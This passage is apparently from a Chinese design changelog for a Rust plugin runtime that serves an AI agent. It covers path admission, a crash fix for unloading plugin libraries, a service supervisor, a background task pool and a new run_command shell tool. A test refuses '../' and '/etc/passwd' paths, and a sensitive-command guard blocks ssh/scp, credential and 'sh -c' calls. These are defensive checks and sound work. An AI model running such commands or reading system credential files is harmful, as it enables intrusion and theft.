→「改文件前要先读」与「读之前要先改过」互为前置，死锁。

现在把**准入**与**排序**分开：

- 准入只看**规范化后的路径是否落在本次迭代允许修改的根之内**
  （`PreparedPluginIteration.allowed_plugin_roots`）。判断复用
  `kernel::plugin_iteration::deepest_matching_writable_root`——与编辑校验同一套
  segment-aware 包含规则（`plugins/ab` 不含 `plugins/abc`），`..` 与绝对路径由
  `normalize_rel_path` 先挡掉。越界文本逐字节稳定：
  `path is outside this iteration's plugin roots: <path>`。
- `focus_context_paths` / `all_context_paths` 彻底退出准入：前者只决定
  `list_context_files` 的瘦身列表与提示顺序，原先用于准入的 `visible_context_paths`
  已删除。`list_context_files` 的 `focus` / `all`、`scope_expanded`、`hidden_count` 语义不变。
- 「hidden behind the structural focus shortlist」拒绝臂删除（它也是准入，不是排序）；
  system prompt 与 `read_context_files` / `list_context_files` 工具描述同步为
  「短名单只影响建议顺序，子树内文件都可读」。
- root 模式的允许根含 `plugins` catch-all，所以 `plugins/` 下任意文件（包括
  `plugins/Cargo.toml` 与还没被编辑过的新文件）第一轮就可读；单插件迭代的可读面
  是该插件根（`plugins/<root>/…`）**外加 workspace 根 manifest**——edit policy 对
  `plugins/Cargo.toml` 有无条件特例（新顶层插件要进 workspace members），可读面
  严格覆盖可改面。`docs/agent/**` 这类只读生成文档仍可读，但可读集合不再受
  `all_paths` 影响。

**测试**（`crates/cordis-agent/tests/iteration_pipeline.rs`）：
`a_context_file_inside_the_allowed_roots_reads_before_any_edit`、
`a_root_mode_iteration_reads_a_plugin_file_before_any_edit`、
`a_context_file_hidden_by_the_focus_shortlist_still_reads`（含 `hidden_count` / `scope_expanded` 断言）、
`a_context_path_outside_the_allowed_plugin_roots_is_refused`（`plugins/mini-evil` 验证
segment-aware 包含；`../`、`/etc/passwd` 的文本逐字节断言）、
`a_single_plugin_iteration_reads_the_workspace_manifest_but_no_other_plugin`（单插件
迭代读得到 `plugins/Cargo.toml`、读不到别的插件源码）、
`an_empty_or_whitespace_context_path_is_refused`。

### 3.44 服务节点不再被 `dlclose`：线程契约 + 默认 Retain（2026-11-26，修 SIGSEGV）

线上 `serve` 每次启动都 SIGSEGV（systemd 已重启 2613 次）。gdb 回溯里 fault 线程的入口跳到
地址 0（`alloc::boxed::call_once` → `std::sys::thread::unix::thread_start`），是典型的
「线程还在跑、代码段已被 unmap」。

根因：`plugin/invoke.rs` 的 keep-alive（`TASK_LIBRARIES` / `RETAINED_TASK_LIBRARIES`）只对
`NodeType::Task` 节点生效。`qq::qq_serve` 现在是普通节点（`node_doc`），invoke 返回时它 open
的 `LoadedDylibApi` 被 drop → `dlclose`，而 `handle` 里 spawn 的 HTTP server / message poller
线程还在 `qq.so` 的代码里 → 下一次醒来跳到未映射地址。

修法分两层，合起来保证「只要插件线程可能还在跑，映射就还在」：

- **默认 Retain**：`LoadedDylibApi` 的 drop 策略默认是 `UnloadPolicy::Retain`——没人担保的
  句柄绝不 unmap（旧行为是无条件 `dlclose`）。这样 invoke 路径即使完全不认识节点类型也不会
  再犯这次的错；artifact docs 提取、tooling 的 docs 回写等 open 点同样受益。
- **可 join 的线程契约**（不再只用「泄漏映射」换安全）：SDK 新增
  `service_threads` 模块与 `ServiceThreads::spawn`（返回 `ThreadTicket`），`export_plugin_api!`
  随之导出 `_cordis_live_service_threads` / `_cordis_join_service_threads`。invoke 返回后
  runtime 读 live 计数：>0（或 `NodeType::Task`）→ 句柄进 `HELD_PLUGIN_LIBRARIES`；reload /
  插件移除 / 文档变更时先 `unload_plugin_library` → `join(timeout)` → 只有 0 存活线程才
  `dlclose`。同镜像替换（identity 相同）只释放旧的 `dlopen` 引用，不 unmapped。
- **显式卸载许可**：`cordis_plugin_sdk::allow_plugin_unload!()` 导出
  `_cordis_allows_unload() -> bool`（默认缺符号＝false）。live 计数不是充分条件——裸
  `std::thread::spawn` 的线程根本不在契约里，计数天然是 0。所以 `UnloadPolicy::Release`
  只在「有许可 **且** live==0」时生效；未声明许可的镜像永远 retain。qq / feishu /
  llm_openai 在把全部后台线程迁到 `ServiceThreads::spawn` 后各自声明了许可。
- **无法证明就保留**：没有许可的旧工件、没有 join 契约、或线程超过
  `THREAD_JOIN_TIMEOUT_MS`（5s）拒绝退出，一律保留映射并打印
  `plugin <path> unloaded without joined threads; retained`（`retain_with_diagnostic`，
  消息逐字节测试）。
- **只读检查不钉旧 inode**：`read_plugin_docs` / `inspect_dylib_contract` 从不调用
  `handle`，读完即 `release_on_drop`。此前它们用默认 Retain 把旧 inode 钉在 artifact
  路径上，`stage_then_rename_file` 换文件后下一次 `dlopen` 会撞上同名路径的陈旧
  link_map（`dlsym` 读坏 `strtab` → SIGSEGV）。这是排查本轮时在
  `host_build_coverage::iterate_plugins_rolls_back_on_rebuild_failure` 上暴露并修掉的
  第二个崩溃。
- `TASK_LIBRARIES` 改名 `HELD_PLUGIN_LIBRARIES`：不再只服务 Task 节点，且按
  `(path, dev/ino)` 决定「同镜像释放引用」还是「换镜像先 join 再卸载」。

**约定（写进 contracts-and-loading 4.1）**：插件里任何跨 invoke 存活的线程都必须用
`ServiceThreads::spawn`；裸 `std::thread::spawn` 不计入契约，runtime 会判定可安全卸载——正是
这次事故的形态。qq / feishu / llm_openai 的 HTTP、WS、poller、SSE reader 已全部迁移。

**2026-11-27 第二次 SIGSEGV：根因在依赖，不在插件源码。** 迁移完插件自己的线程后，reload qq
仍在 6 秒内崩。gdb 抓到故障线程**没有名字**（`ServiceThreads::spawn` 会命名线程），栈全在
已卸载的 `qq.so` 上：`tiny_http::Server` 内部 `thread::spawn` 出 accept 线程和连接池
（`TaskPool`）线程，`ServiceThreads` 注册不到它们——所以 `live == 0` 是假证据，
`allow_plugin_unload!()` 的声明在依赖层面是假的。修法不是再加一个源码正则，而是把隐藏线程
消掉：qq / feishu 的 webhook `run_event_loop` 改为在契约线程上直接持有 `TcpListener` 跑
手写 HTTP/1.1（qq：`/health`、`/onebot/event`；feishu：`/health`、`/feishu/event`），
生产依赖里删掉 tiny_http（`src/lib.rs` 的测试 stub 走 dev-dependency）。插件源码的裸 spawn
检查（`scripts/check_raw_threads.py` + CI）仍然必要，但口径是「**含依赖在内**没有不可见
线程」，源码检查只覆盖一半。

**reload 的校验句柄必须验完即释放。** `host/reload.rs` Phase 1 以前把
`Prepared._dylib` 一直持有到函数返回。第二次 reload 同一个 artifact（未重建 → 同一 inode）
时，这个句柄与旧 generation 共享映射：Phase 2 join 掉旧线程并置 shutdown，restart 打开同一
镜像看到 `SERVER_RUNNING == true` 直接空转，随后句柄 drop，插件没有任何线程（`/health`
无响应）。现在校验完立即 `release_on_drop()` + `drop`，Phase 2 才能真卸掉旧镜像，restart
拿到全新镜像。回归：连续 reload qq 两次，两次后 `/health` 均 200，`qq.http / qq.ws /
qq.poller` 线程都在。

**测试**：

- `plugin::dynamic::tests::dropping_a_loaded_dylib_keeps_its_code_mapped`（lib）——打开 fixture
  dylib、复制 vtable 的 `docs` 函数指针、drop 句柄，断言句柄进了 retained 列表且函数指针仍可
  调用；`retain_with_diagnostic_records_the_message_and_keeps_the_mapping` 断言诊断文本与保留
  行为；`release_on_drop_really_closes_the_mapping` 断言 join 干净后才真的 `dlclose`；
  `retention_diagnostic_is_byte_exact` 锁死诊断文本。
- `tests/invoke_coverage.rs`（集成，全部用 `svcmini` 现场编译的 dylib，不真起 HTTP 服务）：
  `service_node_threads_keep_the_dylib_mapped_until_joined`（非 Task 服务节点 + 已登记线程 →
  保留且线程继续执行 dylib 代码）、`a_thread_that_refuses_to_exit_keeps_the_dylib_retained`
  （join 超时 → 保留 + 诊断）、
  `a_legacy_dylib_without_the_thread_contract_is_retained_with_a_diagnostic`（无许可旧 dylib →
  retain + 逐字节诊断 + 裸线程仍能写 marker）、`task_library_is_joined_and_released_on_unload`
  （join 干净 → 释放）、`an_opted_in_plugin_without_threads_is_released_at_invoke`
  （有许可 + live==0 → invoke 返回即释放）、
  `replacing_the_artifact_image_joins_the_old_handle`（换镜像先 join 旧句柄再释放）。
  四条判据各有一条用例：有许可+live==0 → 释放；有许可+live>0 → 保留；
  无许可 → 保留（即使 live==0）；符号缺失 → 保留 + 逐字节诊断。
- `fixtures/plugins/{qq,feishu}` 的 `http_server_tests` / `webhook_server_tests`（插件单测）：
  手写 HTTP 解析的 method/path/headers/body、64 KiB 头上限、16 MiB body 上限、截断 body、
  `/health` 200、未知路由 404、畸形请求 400，以及 OneBot 签名「有 token 才校验」的判定。
- `host::ffi_panic_seam_tests::reloading_the_same_artifact_twice_releases_both_handles`：
  第二次 reload 同一 artifact 时必须释放「Phase-1 校验句柄 + 旧 generation」两个引用
  （否则旧镜像被钉住，restart 打开同一镜像空转，插件丢了全部线程）；
  `reload_invokes_task_stop_handler_without_panic` 覆盖正常 stop 路径（invoke + 静默诊断）。
- `scripts/test_check_raw_threads.py`（标准库 unittest，CI 门禁）：为脚本建合成
  `plugins/*/src/**/*.rs` 树，覆盖违规 / 带非空理由的豁免 / 空理由 / `#[cfg(test)]` 模块与
  单条目内 / 注释掉的代码与字符串 / `tests/` 目录不扫，断言退出码与 `文件:行: 违规` 输出。
- 反向验证：把 `Drop` 改回 `drop(lib)` 后
  `service_node_threads_keep_the_dylib_mapped_until_joined` 以 `signal: 11, SIGSEGV` 失败。
- 顺带修 `host::ffi_panic_seam_tests::stop_handler_panic_is_caught_and_reload_path_survives`：
  它靠 `qq::qq_serve` 是 Task 节点来触发 stop handler，改为 reload `feishu`
  （`feishu_serve` 仍是 Task），断言与注入逻辑不变。

**已知限制与静态补强**：`_cordis_allows_unload` 在运行期无法验证——裸
`std::thread::spawn` 不在注册表里，`live == 0` 只是假证据。运行期防线仍是「没有许可就不
卸载」，而「有许可」这一半现在由 CI 静态门禁兜住：`scripts/check_raw_threads.py` 扫描
`fixtures/plugins/*/src/**/*.rs`，`#[cfg(test)]` 之外出现裸 `std::thread::spawn` /
`thread::spawn` 即失败并逐条打印 `文件:行: 违规`；确实短命、调用方在函数内 join 得住的线程
必须在上一非空行写 `// cordis:allow-raw-thread: <非空理由>` 才豁免（空理由同样失败）。
脚本只依赖 Python 标准库，自带合成样例测试（违规 / 有理由豁免 / 空理由 / 测试模块内 /
注释掉的代码 / 字符串 / `tests/` 目录），并挂进 ci.yml 的 `raw-thread contract` step。
于是「声明」与「事实」之间的缺口从今天起是 CI 红灯，而不是等下一次 SIGSEGV 才发现。
代价：未迁移的插件每次 reload 泄漏一份映射（线程无法 join，只能保留）；已迁移的插件
reload 时正常释放。qq / feishu / llm_openai 已迁移；其它内置插件没有跨 invoke 线程，保持
默认（不声明许可，保留映射）。


### 3.45 服务线程死亡后的进程内自愈：端口 + 线程契约监管（2026-11-30）

**事故**：`cordisclaw` 进程活了 3 天、`systemctl is-active` 始终 active，但 `qq_serve`（8099）和
`qq_ws_serve`（8002）的监听端口早就没了。NapCat 往空端口推了 2.5 天事件，一条没送到；进程
自认为健康，因为没有任何代码检查服务是否还在。用户明确禁止用 systemd 重启恢复：重启会丢掉
691 个会话的运行时状态，且 crash loop 曾重启 2613 次。

**修法**：`crates/cordis-runtime/src/service/supervisor.rs`（纯策略 + 探针）与
`crates/cordis-runtime/src/host/service_guard.rs`（记录、后台循环、状态出口）。CLI 在跑完
`fixtures/startup_invoke.json` 后调用 `RuntimeHost::start_service_supervisor`，对每个被 startup
invoke 过的节点建立一条 `ServiceRecord`（fqn、启动时间、最后健康时间、重启次数、连续失败数、
last_error、下次检查时间）。

健康判据**两条都实现、有证据就都应用**：

1. **监听端口**：payload 里声明的 `port`（递归查找，兼容 `{"payload":{"port":…}}` 包装）必须仍
   有人 LISTEN。探针是 `TcpListener::bind(("0.0.0.0", port))`：成功 = 没人监听 = unhealthy，
   `AddrInUse` = healthy；不用外部命令、不读 `/proc`。只有 `AddrInUse` 算存活，权限错误不会
   被误判成"有人在听"。
2. **ServiceThreads 契约**：插件若导出 `_cordis_live_service_threads`，`live() > 0` 才算健康。
   `None`（没声明契约）不等于 0——只有在能证明线程死亡时才据此重启，避免误杀。
   没有端口也没有契约的节点一律视为健康：supervisor 只根据证据行动。

发现不健康 → 在同进程 `invoke` 同一节点，打印
`service <fqn> unhealthy -> restarting (attempt N)`；重启后至少等 `restart_grace_ms` 再判定，
一次故障不会在连续 tick 里烧光重启预算。连续 3 次重启仍不健康 → `failing`，`last_error` 变成
`failing after 3 restart attempts: <原因>`。**`failing` 是慢重试态、不是终态**（2026-12-02
修正，见 3.47）：首次退避 `failing_retry_ms`（默认 5 分钟），之后每次翻倍、封顶
`max_failing_retry_ms`（默认 30 分钟），每次到期都真的再 `invoke` 一次，诊断行是
`service <fqn> retrying after failing (attempt N)`；只有探针报 healthy 才清零退出 failing。
**进程在任何路径都不会因服务失败而退出**：`run_startup_invocation` 失败只记日志，supervisor
的 restart 失败只记 `last_error`，没有 `process::exit`。

**可观测性**：`get_kernel_status` 新增 `services: [{fqn, healthy, restarts, last_restart_ms,
last_error}]`。`RuntimeHost::service_health()` 在**读取时重新探针**，所以两次 loop tick 之间
问状态也不会把死端口报成 healthy。控制 socket 新增只读 `{"action":"get_service_health"}`，
返回同样的数组。

**健康汇报改造（同日）**：此前每小时发的
`✅ Self-check | N plugins | M nodes | 0 zombies` 全是虚荣指标——插件数/节点数不会因端口死亡
而变，zombies 恒为 0，所以 2.5 天断流期间它一直显示 ✅。现在由纯函数
`kernel::health::format_health_line(HealthSnapshot)` 生成：

- 正常：`✅ 在线 2d4h | 3/3 服务 | 入站 3m 前 | 重启 0 | 失败 0`
- 异常：`⚠ 6h12m 无入站消息 | qq::qq_serve unhealthy (restarts 2) | 3 服务中 2 正常 | 重启 1 | 失败 1`

判定规则：全部服务 healthy、无僵尸、入站批次在 2 小时内（从未收到则要求启动不足 2 小时）→
`✅`；否则 `⚠`，并按时效严重度排序（入站静默 → 不健康服务 → 僵尸，后者只在非 0 时出现）。
入站时刻由 `RuntimeHost.last_inbound_ms`（`AtomicU64`，0 = 从未）承载：inbox 循环每收到一个
分片批次调用一次 `record_inbound_batch()`，只读房间的 `agent_ingest` 同样调用（它不经过
`agent_send`）。服务健康直接读 supervisor 的 `service_health()`，`重启 N` 是 `restarts > 0` 的
服务数，`失败 M` 是当前 unhealthy 的服务数。

**测试**：
- `kernel::health::tests`：正常（含 `3/3`）、服务 unhealthy（含 fqn + restarts）、6h12m 无入站、
  从未入站且启动 <2h / >2h、恰好 2h 边界、僵尸有无（0 时不出现在文本里）、时长格式
  （`0s/45s/1m30s/15m/6h12m/2d4h`）、`run_check` 全链路。
- `host::tests::agent_ingest_records_inbound_activity`：只读房间的 inbox 入口必须推进
  `last_inbound_ms`。

**避免误杀**：只监管 startup invoke 过的节点；只在证据成立时判定；重启后有 grace；failing 后
退避；`None` 契约不当作 0。qq 插件侧同时修了"幂等"的判据——原来只看 `SERVER_RUNNING` 布尔
（线程死了也还是 true），现在同时看 accept 线程 `is_finished()` 和端口是否还能 bind，并用
`SERVER_GENERATION` 让丢失 socket 的旧循环退出；`qq_serve`/`qq_ws_serve` 因此能被 supervisor
真正拉起来，而不是回一个假的 "listening"。

**测试**：
- `service::supervisor::tests`（9 个单测）：`declared_port` 嵌套/数组/非 u16/junk、端口探针
  正反、两条判据的四种组合、grace 内不动作、3 次后 failing 且退避、失败重启计数、
  `restart_outcome` 对 `ok:false`/缺字段/非 JSON/Err 的判定。
- `tests/service_supervisor.rs`（集成，现场编译 `suicide` 插件）：
  `supervisor_restarts_a_suicide_service_and_reports_unhealthy_qq`（线程起完即退 → supervisor
  在 10s 内重新 invoke，进程仍可回答 status/快照仍在；`services` 字段形状逐键断言；死端口上的
  `qq::qq_serve` 读 unhealthy）；
  `supervisor_marks_a_service_failing_after_three_restarts`（3 次失败 → failing，200ms 窗口
  内 restarts 不再增长；未注册插件的 restart 错误被记录成 `restart failed:` 而不是退出）。
- `fixtures/plugins/qq` 的 `serve_tests::qq_serve_restarts_after_thread_dies_and_stays_idempotent`：
  线程死而 flag 仍 true 时重新 invoke 必须重新 bind；健康时重复 start 不换线程。

**实机验证（2026-11-30，部署后）**：SIGTERM 优雅停机写入 `data/memory/shutdown.json`，重启后
`[crash-recovery] recovered 692 session(s)`（`data/sessions/*.json` 693 个文件 = 692 个会话 +
`index.json`），随后 `[supervisor] watching 3 service(s)`。用 `ss -K -t -l sport = :8099`
销毁监听 socket（进程与线程都不杀）→ 2 秒内 `ss` 无 8099；supervisor 打印
`service qq::qq_serve unhealthy -> restarting (attempt 1)` 并重新 bind（fd 3 → fd 9）；
25 秒后 `ss` 重新有 8099，`systemctl is-active` 仍 active，`MainPID` 前后都是 3158309。
对 8002 重复同一实验，`qq::qq_ws_serve` 同样被救回，8099 未受影响，PID 不变。
控制 socket `{"action":"get_service_health"}` 返回 `qq::qq_serve healthy=true restarts=1
last_error="port 8099 is not listening"`，三个服务全部 healthy。

### 3.46 长节点调用派到后台任务池：`start_task` / `get_task`（2026-11-30）

**问题**：`invoke_plugin` 是同步的。生图、抓网页、跑一次插件迭代这类长节点会占住整个回合，
模型在等结果期间既不能继续思考，也无法被用户插话。

**实现**：`crates/cordis-runtime/src/service/tasks.rs`（池 + 注册表），
`crates/cordis-runtime/src/agent_tools.rs`（两个工具常量与 host 侧校验），
`crates/cordis-agent/src/imp.rs`（工具 dispatch），`crates/cordis-runtime/src/host/agent.rs`
（`SnapshotTaskRunner`、`start_background_task` / `get_background_task` / `shutdown_tasks`）。

工具契约：

```
start_task(node_fqn | plugin_path + node_id, payload_json)
  -> {"task_id": "task-N", "state": "running", "result": null, "error": null,
      "started_at_ms": <ms>, "finished_at_ms": null}
get_task(task_id)
  -> {"task_id", "state": "running|done|failed|cancelled",
      "result": <json|null>, "error": <string|null>, "started_at_ms", "finished_at_ms"}
```

四条硬约束：

1. **有上限**：固定 `DEFAULT_TASK_WORKERS = 4` 个 worker + `DEFAULT_TASK_QUEUE_CAPACITY = 32`
   个排队位。队列满时 `start_task` 返回
   `background task queue is full (capacity 32); wait for a running task to finish before starting another`，
   不无限堆积；池关闭后返回 `background task pool is shutting down; cannot start new tasks`。
2. **可 join / 可取消**：每个任务在 `TaskPool` 的 `BTreeMap` 注册表里有一条
   `TaskStatus`。`TaskPool::shutdown`（`RuntimeHost::shutdown_tasks`，`Drop` 里也会调）
   先置 `closing` 并清空队列（排队任务直接 `cancelled`），再最多等
   `DEFAULT_TASK_SHUTDOWN_TIMEOUT_MS = 5_000` 让运行中的任务结束；超时则把它标成
   `cancelled` 并 detach 该 worker。worker 持有 `Arc<TaskPoolInner>`，迟到的
   `finish` 看到状态已不是 `running` 就什么都不做——取消不会变成 panic 或 use-after-free。
   惰性排队任务在提交时就算 `running`（对调用方而言任务已存在），`get_task` 的
   `started_at_ms` 是提交时刻。
3. **库不被卸载**：`plugin::invoke::TaskLibraryLease` 按插件路径引用计数，任务**从提交到
   结束**（排队中也算）持有租约；键先过 `normalize_plugin_path`，所以 `/demo` 与 `demo`
   是同一个租约键，reload 的 `unload_plugin_library("demo")` 能看到它。`unload_plugin_library_with_timeout` 在卸载前用
   `wait_for_task_leases` 轮询租约，超时就打印
   `plugin <path> still has N background task(s); retained until they finish` 并保留 mapping。
   另外任务在提交时 pin 住当时的 `Arc<RuntimeSnapshot>`，所以 reload 后仍跑旧快照的插件集，
   快照的 staged 产物目录也不会被回收。`invoke` 本身每次调用都 `dlopen` 并在调用期间持有句柄，
   租约覆盖的是"全局 held handle 被 reload 提前 drop"这一半。
4. **状态可查**：`done` 存 `result`，`failed` 存 `error` 文本（含插件错误原文），
   `cancelled` 两者皆空。插件以 `{"ok":false,"error":…}` 报告操作失败（与
   `service::supervisor::restart_outcome` 同一约定）时
   `task_outcome_from_payload` 把它判成 `failed`，`error` 为
   `plugin reported failure: <插件原文>`，而不是一个"成功但 result.ok=false"的任务。完成记录默认保留 5 分钟（`TASK_RESULT_RETENTION_MS = 300_000`），
   并按 `DEFAULT_MAX_FINISHED_TASKS = 64` 上限淘汰最旧的；清理在 `submit` / `get` / `finish`
   时顺带执行。

**执行体复用现有 invoke 路径**：`SnapshotTaskRunner` 在 worker 线程上对提交时捕获的
`RuntimeSnapshot` 调 `snapshot.invoke(...)`，与 `invoke_plugin` 走同一个
`invoke_registered_plugin_with_settings`（payload 校验、settings 合并、ABI/docs 校验、
`catch_unwind` 都一致）。dispatch 处同样调用 `inject_turn_meta`：后台插件看到的 `__meta`
是 kernel 注入的调用方身份，不是模型自己塞的字段——否则没有 `__meta` 的调用会被 qq/gacha
这类插件当成 CLI 操作员，等于给后台任务一个提权口子。发起任务的 `session_id` 随 job 传入
runner，worker 上重新执行 `guard_iteration_channel_speak`，所以渠道拦截不只在工具入口生效。

**第一版限制（已在工具描述里写明）**：

- `start_task` **拒绝渠道节点**（节点名符合 `<plugin>_send` / `<plugin>_send_image` 且
  `agent_accessible`）：
  `start_task refuses channel node <p>::<n>: a background task must not speak into a room. Call invoke_plugin in this turn instead.`
  后台任务没有会话上下文，放行就是绕过迭代会话的渠道拦截。
- `start_task` **拒绝 `NodeType::Task` 服务节点**：
  `start_task refuses service node <p>::<n>: it owns a long-running service lifecycle. Call invoke_plugin in this turn instead.`
  服务归 supervisor 管，不能当一次性任务跑。
- 节点仍须 `agent_accessible`；`node_fqn` 必须写成 `<plugin>::<node>`，或拆成
  `plugin_path` + `node_id`；`plugin_path` 为空时按"唯一声明该节点的插件"反查（与
  `invoke_plugin` 相同）。

**测试**：
- `service::tasks::tests`（18 个单测）：默认上限常量、状态名序列化、成功/失败/panic、
  队列满逐字节错误、关闭后拒绝提交且 shutdown 幂等、排队与运行中任务的取消（含"迟到的
  finish 不覆盖 cancelled"）、5 秒窗口内等到任务结束再 join、时间窗口保留、数量上限
  淘汰最旧、未知 id、排队任务可见、0 worker 兜底、租约计数（提交即持有、结束释放）。
- `plugin::invoke::task_library_lease_tests`：租约按插件路径引用计数；租约未释放时
  `unload_plugin_library_with_timeout` 保留 held handle，释放后才移除。
- `agent_tools::cov_agent_tests`：`start_task` 立即返回 running、`get_task` 最终 done 且
  result 正确；空 `plugin_path` 反查；渠道/服务节点逐字节拒绝；不可访问节点与未知节点错误；
  未知 task id 逐字节错误；插件返回 `{"ok":false,"error":…}` 时 state=failed 且 error 可读；
  慢节点（`/bin/sh -c "sleep 0.4; cat"`）上 `start_task` < 250ms 而 `get_task` 总耗时
  ≥ 300ms（回合未被阻塞）。
- `cordis-agent`：两种 target 形状的 dispatch、三种畸形参数逐字节错误、`get_task` 透传、
  两个工具在 `tool_specs()` 中可见。

### 3.47 failing 不再是终态 + 陈旧的线程 shutdown 标志（2026-12-02）

**事故**：QQ 断流 20 小时。`get_service_health` 显示 `qq::qq_serve healthy=false restarts=6`、
`qq::qq_ws_serve healthy=false restarts=5`，`last_restart_ms` 停在 04:51；最后一条恢复日志
是 `failing after …`，之后再无任何 restart 尝试。两个根因叠加：

**根因 A：`failing` 被当成终态。** `ServiceRecord::observe` 在 `failing` 分支里只
`set last_error + 下次探测`，返回 `ServiceAction::Failing`；`host/service_guard.rs` 只在
`ServiceAction::Restart` 时 invoke。于是连续失败 3 次后，临时故障变成永久死亡，只有人工重启
进程能恢复——这次就是 18 小时。

**修法**：`failing` 改为慢重试态。`ServiceAction::Failing` 只在“刚进入 failing”那一轮返回
一次；之后每个到期的探针返回 `Restart`，由 `record_restart` 重排下一次：
`failing_retry_ms × 2^k`、封顶 `max_failing_retry_ms`、下限 `failing_retry_ms`（配置新增
`max_failing_retry_ms`，默认 300 s → 1 800 s）。观测到 healthy 时 `failing`、连续失败计数、
退避全部清零。service_guard 对慢重试打印独立诊断
`service <fqn> retrying after failing (attempt N)`，与最初三次的
`unhealthy -> restarting (attempt N)` 区分。默认节奏：5 min → 10 → 20 → 30 → 30 …，永不放弃。

**根因 B：插件镜像里的 `ServiceThreads` shutdown 标志从不清除。** `run_event_loop`
（`fixtures/plugins/qq/src/lib.rs`）的退出条件里有
`|| ServiceThreads::shutdown_requested()`；`start_ws_server` 同样。这个标志是**插件镜像
全局**的：`ServiceThreads::join_all`（runtime 在 `unload_plugin_library` 里调用）先置 true，
但从不清回 false。reload 的卸载若因某个线程（典型是正在跑 agent 回合的 poller）超过 5 s
join 超时，runtime 会保留该镜像（`unload_joined_with_timeout` → `retain_with_diagnostic`），
下一次 `qq_serve` 的 `dlopen` 拿回的是**同一份映射、同一批静态变量**：`handle_qq_serve`
老老实实 bind 了端口、spawn 了新线程，但新线程第一拍就读到陈旧的
`shutdown_requested() == true` 立刻退出——socket 随之关闭。于是插件回答 "HTTP server
listening"（`ok=true`），健康探针却永远 unhealthy；WS 还会先打印
`[qq] WebSocket server listening on port 8002` 再静默退出，正好对现场那两行日志。
`SERVER_RUNNING`/`SERVER_GENERATION`/`http_thread_alive` 都覆盖不了这条路径：它们只能证明
“旧线程没了”，不能证明“新线程不会立刻死”。

**修法**：`ServiceThreads::join_all` 在 join 结束（含超时）后把 `SHUTDOWN` 清回 false——
关闭请求只属于调用那一刻存在的线程；被保留的镜像再次起服务时不得继承上一代的关闭请求。
`fixtures/plugins/qq` 同时补上现场缺失的诊断：HTTP accept 线程启动/退出都打印
`[qq] HTTP server listening on port <p> (generation <g>)` / `shutting down`，让“bind 了但
线程立刻死”在事后可辨认。`qq_serve`/`qq_ws_serve` 的幂等判据保持“标志 + 线程 + 端口探针”
三者同时成立才算在跑，端口能重新 bind 就必须重 bind。

**测试**：
- `service::supervisor::tests`：`failing` 到期返回 `Restart`（等待期内 `Idle`）、退避序列
  1 s/2 s/3 s 封顶、失败重启在 failing 下仍走封顶退避、healthy 清空 failing/退避。
- `invoke_coverage::supervisor_marks_a_service_failing_after_three_restarts`：进入 failing
  后先证明 120 ms 内无热重试，再等到 `restarts` 继续增长（慢重试真的发生）。
- `cordis-plugin-sdk::service_threads::tests`：`join_all` 结束后
  `shutdown_requested() == false`；被保留的镜像里新 spawn 的协作循环能真正跑起来
  （未修前该用例以 “Disconnected” 失败，已实测）。
- `fixtures/plugins/qq` `serve_tests::qq_serve_rebinds_when_flag_is_true_but_the_socket_is_gone`：
  标志为 true、ticket 还活着但没有 socket 时再次 invoke 必须重新 bind（把判据退回
  `if !*running` 会失败，已实测）。

### 3.48 把 shell 能力真正交给 agent：`run_command` 工具化（2026-12-05）

**缺口**：`RuntimeHost::agent_run_command` 早就实现了（`check_sensitive_command`
守卫 → `shell_words` 分词 → `Command::new(argv[0]).args(...)` → 在 workspace
根目录执行 → 返回 `exit_code/stdout/stderr`），但它**没有暴露成工具**：
`AGENT_TOOL_RUN_COMMAND` 不存在，`shell_agent_tools()` 没有 spec，dispatch
没有分支，迭代会话的独立工具清单里也没有。结果 bot 被问到“机器上有没有
ffmpeg”时只能说“shell 那条我调不了，没权限”。

**改动**：

- `crates/cordis-runtime/src/agent_tools.rs`：新增
  `AGENT_TOOL_RUN_COMMAND = "run_command"` 与 `RunCommandArgs { command }`。
- `crates/cordis-agent/src/imp.rs`：`shell_agent_tools()` 增加 `run_command`
  spec；`execute_tool` 增加分支调用 `host.agent_run_command(&args.command)`。
  不存在的程序 / 敏感命令 / 空串是 `Err`，非零退出码是带 `exit_code` 的
  正常结果；两者都不 panic。
- `crates/cordis-agent/src/iteration/backend.rs`：迭代会话此前有**独立**的
  15 项工具 allowlist，现在把列表抽成 `iteration_tool_specs()` 并加入同一
  个 `run_command` spec + dispatch 分支；`record_iteration_summary` 仍按
  会话状态条件追加。

**语义与安全**：工具描述里写明这是**真执行**——argv 直接 dispatch、在当前
workspace 根目录运行、不经过 shell（管道 / 重定向 / `&&` / `$()` 都是字面
argv，必须按 argv 形式传参）、返回 `exit_code/stdout/stderr`；同时写明
`check_sensitive_command` 会拒绝 ssh/scp/凭据、敏感路径与 `sh -c` 这类
shell 解释器调用，并要求不要执行来源不明的命令、不要做删除/写系统路径
等破坏性操作。**没有新增 allowlist**：用户明确要 shell 权限，守卫仍是唯一
的拒绝面。

**测试**：runtime lib 真实跑 `/bin/echo hello`、脚本 `exit 3`、不存在的
程序（逐字节 I/O 错误）、ssh 敏感命令、空串（`sh -c` 等解释器拒绝由既有
security 回归测试覆盖）；agent lib 断言 spec
在 `shell_agent_tools()`、迭代清单里且描述含安全关键词，并用 FakeHost
驱动 dispatch 分支；`iteration_pipeline` 集成测试经真实 host 跑
`echo hi` / `exit 3` / 不存在的程序 / 敏感命令 / 空串。

### 3.49 能力清单进 `get_kernel_status`，把"做不到"纳入复盘（2026-12-07）

**缺口**：bot 总说"做不了 / 没有这个功能"，而没有一份"我现在能做什么"的
清单可查。这一周的"做不了"里有三次是错的：`run_command` 已实现只是没接上、
`video_frames` 节点早就在、迭代失败其实是 issue 劫持。说"不能"的成本远低于
查证，所以它必须先看到一张清单，复盘再追问"说之前查过吗"。

**改动**：

- `crates/cordis-runtime/src/host/mod.rs`：`KernelStatus` 新增
  `capabilities: {plugins: [{path, loaded, pinned, node_count,
  agent_accessible_node_count, nodes: [{id, agent_accessible, summary}]}],
  counts: {plugins, nodes, agent_accessible_nodes}}`。清单由
  `RuntimeSnapshot::capabilities(full)` 从**已注册的 manifest 元数据**
  （`RegisteredPlugin::docs`）生成：不 `dlopen`、不读盘、只拿一次读锁；
  插件按 `path` 排序，节点保留 `interfaces.json` 的**声明顺序**
  （`fs_read, fs_list, fs_search` / `ocr_image, video_frames, shrink_image`），
  `summary` 取 docs 里的一句话（没有则空串）。
- **体积控制**：默认 `full=false` 只列 `agent_accessible` 节点，并给每个插件
  一行 `node_count` / `agent_accessible_node_count`；`counts` 始终描述完整
  注册表。`full=true` 才列出被访问闸门拒绝的节点。
- `RuntimeHost::kernel_status_with(full)` 填充该段（`kernel_status()` 是
  `full=false` 的简写）；`agent_kernel_status(full)` / `get_kernel_status`
